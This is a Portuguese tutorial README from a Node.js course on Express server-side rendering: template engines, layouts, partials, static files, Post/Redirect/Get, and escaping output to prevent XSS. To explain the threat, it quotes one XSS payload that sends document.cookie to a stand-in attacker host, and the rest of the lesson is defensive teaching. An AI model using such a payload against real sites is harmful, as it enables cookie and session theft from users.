# 19 — Templates e renderização no servidor

> Gerar HTML no servidor com Express: `app.engine`, `app.set('views')`, `res.render`, *layouts* e *partials*, arquivos estáticos, formulários com o padrão **Post/Redirect/Get** e — o ponto mais importante — **escape de saída contra XSS**.

[⬅ Aula anterior](../18-middlewares/README.md) · [Módulo 05](../README.md) · [Próximo módulo ➡](../../06-projetos-praticos/README.md)

## Objetivos de aprendizagem

- Entender como o Express integra *template engines* (`app.engine`, `views`, `view engine`, `res.render`, `res.locals`).
- Construir e usar um mini *engine* para entender o mecanismo (variáveis escapadas, laços, condicionais, partials, layout).
- Prevenir XSS escapando toda saída por padrão.
- Servir arquivos estáticos com `express.static` e cache adequado.
- Processar formulários (`express.urlencoded`) com validação e o padrão Post/Redirect/Get.

## Pré-requisitos

- [Middlewares](../18-middlewares/README.md).
- HTML básico (formulários).

## Introdução conceitual

**Renderização no servidor (SSR)**: o servidor combina um *template* (HTML com marcações) com dados e envia HTML pronto ao navegador. É ideal para sites de conteúdo, painéis administrativos e páginas que precisam de SEO ou funcionar sem JavaScript.

Um *template engine* é apenas uma função `(caminhoDoArquivo, dados, callback)`. O Express:

1. resolve o arquivo em `app.get('views')` com a extensão de `app.get('view engine')`;
2. mescla `app.locals`, `res.locals` e os dados passados para `res.render`;
3. chama o engine e envia o HTML com `content-type: text/html`.

## Como funciona

### XSS (Cross-Site Scripting)

Se um usuário cadastra o nome `<script>fetch('https://evil.example/?c='+document.cookie)</script>` e o template insere esse valor **sem escapar**, o script roda no navegador de **todos** que visualizarem a página. A defesa principal é **escapar por padrão**:

| Caractere | Entidade |
|---|---|
| `&` | `&amp;` |
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#39;` |

Saída **sem escape** (`{{{ html }}}` no mini engine, `<%- %>` no EJS, `!{}` no Pug) só para HTML que **você** gerou/sanitizou. Escapar HTML não protege outros contextos (atributos `href`/`src` com `javascript:`, CSS, dentro de `<script>`): valide URLs e use uma **Content-Security-Policy** como defesa adicional.

### Sintaxe do mini engine desta aula

| Marcação | Efeito |
|---|---|
| `{{ user.name }}` | Valor **escapado** (caminho com pontos) |
| `{{{ html }}}` | Valor **sem escape** (use com extremo cuidado) |
| `{{#each items}} ... {{/each}}` | Laço; dentro, `{{ this }}` ou `{{ this.campo }}`, `{{ @index }}` |
| `{{#if cond}} ... {{else}} ... {{/if}}` | Condicional |
| `{{> partials/header}}` | Inclui outro template com os mesmos dados |

Layout: se os dados tiverem `layout: 'layout'`, a página é renderizada e inserida em `{{{ body }}}` do layout.

> O mini engine é **didático** (sem aninhamento de blocos do mesmo tipo, sem helpers). Em projetos reais use engines mantidos: **EJS**, **Pug**, **Handlebars**, **Nunjucks** ou **Eta** — todos com escape por padrão.

## Sintaxe e principais características

```js
import express from 'express';
import { renderFile } from './engine/mini-engine.js';

const app = express();
app.engine('html', renderFile);          // registra o engine para a extensão .html
app.set('views', './views');
app.set('view engine', 'html');
app.locals.siteName = 'Guia Node.js';    // disponível em todos os templates
app.use(express.static('public', { maxAge: '1h' }));

app.get('/', (req, res) => {
  res.locals.user = req.user;            // disponível nesta requisição
  res.render('home', { title: 'Início', products, layout: 'layout' });
});
```

## Exemplos de código

| Arquivo | Nível | O que demonstra |
|---|---|---|
| [01-exemplo-basico.js](examples/01-exemplo-basico.js) | Básico | Registrar o engine, `res.render`, `app.locals`/`res.locals`, escape × saída bruta (XSS). |
| [02-exemplo-intermediario.js](examples/02-exemplo-intermediario.js) | Intermediário | Layout + partials, listas e condicionais, `express.static` com cache e página 404 renderizada. |
| [03-exemplo-avancado.js](examples/03-exemplo-avancado.js) | Avançado | Formulário com validação, reexibição de erros, Post/Redirect/Get e mensagem *flash* via cookie assinado. |
| [engine/mini-engine.js](examples/engine/mini-engine.js) | Apoio | Implementação do engine (≈75 linhas) com cache de templates. |
| [views/](examples/views/) | Apoio | Templates usados nos exemplos. |

## Explicação linha por linha

Trecho de [engine/mini-engine.js](examples/engine/mini-engine.js):

```js
export function escapeHtml(value) {
  return String(value ?? '')
    .replaceAll('&', '&amp;')     // 1
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');    // 2
}
...
.replace(/\{\{\{\s*([\w.@]+)\s*\}\}\}/g, (_, key) => String(lookup(scope, key) ?? ''))  // 3
.replace(/\{\{\s*([\w.@]+)\s*\}\}/g, (_, key) => escapeHtml(lookup(scope, key)));     // 4
```

1. `&` **primeiro**: senão o `&` das entidades criadas depois seria escapado de novo (`&amp;lt;`).
2. Aspas simples e duplas: necessárias para valores dentro de atributos (`value="{{ name }}"`).
3. Três chaves = saída bruta, processada **antes** para não ser confundida com a forma de duas chaves.
4. Duas chaves = saída escapada: o comportamento **padrão** é o seguro.

## Casos de uso reais

- Painéis administrativos e back-offices.
- Sites institucionais, blogs e páginas com SEO.
- E-mails transacionais (templates de HTML).
- Páginas de erro e de status de uma API.

## Boas práticas

- Escape por padrão; revise cada uso de saída bruta.
- Defina `Content-Security-Policy` (ver [middlewares](../18-middlewares/README.md)).
- Use Post/Redirect/Get após formulários (evita reenvio ao recarregar).
- Proteja formulários contra **CSRF** em aplicações com sessão por cookie (`SameSite=Lax/Strict` + token anti-CSRF).
- Cache de templates em produção (`app.set('view cache', true)`, padrão quando `NODE_ENV=production`).
- `express.static` com `maxAge` e nomes de arquivo com hash para cache longo.

## Erros comuns e como evitá-los

| Erro | Consequência | Correção |
|---|---|---|
| Saída sem escape de dados do usuário | XSS | Escapar por padrão |
| `href="{{ url }}"` com URL do usuário | `javascript:` executa código | Validar protocolo (`http:`/`https:`) |
| Esquecer `express.urlencoded()` | `req.body` undefined em formulários | Registrar o parser |
| Responder 200 após POST de formulário | F5 reenvia o formulário | Redirect 303 para uma página GET |
| Caminho de `views` relativo ao `cwd` | Templates não encontrados | `path.join(import.meta.dirname, 'views')` |

## Vantagens e limitações

**Vantagens:** HTML pronto (rápido no primeiro carregamento, SEO), sem build de front-end, simples de hospedar.

**Limitações:** interatividade rica exige JavaScript no cliente; cada navegação recarrega a página; mistura de apresentação e servidor exige disciplina.

## Comparação com alternativas

| Abordagem | Quando |
|---|---|
| Templates no servidor (EJS, Pug, Handlebars) | Sites de conteúdo, painéis, formulários |
| SPA (React, Vue) + API JSON | Interfaces muito interativas |
| Frameworks SSR modernos (Next.js, Nuxt, Remix/React Router, Astro) | SEO + interatividade com o mesmo código |
| HTML parcial + htmx | Interatividade com pouco JavaScript, mantendo SSR |

## Resumo

- `app.engine` + `views` + `res.render` integram qualquer engine.
- Escapar por padrão é a defesa central contra XSS; saída bruta só para HTML confiável.
- Layouts e partials evitam repetição; Post/Redirect/Get evita reenvios.

## Checklist de aprendizagem

- [ ] Registrei um engine e renderizei uma página com dados.
- [ ] Demonstrei um XSS com saída bruta e corrigi com escape.
- [ ] Criei layout e partials.
- [ ] Implementei um formulário com validação e Post/Redirect/Get.
- [ ] Resolvi os [exercícios](exercises/README.md).

## Referências oficiais

- [Express — Using template engines](https://expressjs.com/en/guide/using-template-engines.html)
- [Express — Developing template engines](https://expressjs.com/en/advanced/developing-template-engines.html)
- [Express — Serving static files](https://expressjs.com/en/starter/static-files.html)
- [`res.render`](https://expressjs.com/en/5x/api.html#res.render)
- [OWASP — Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP — Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
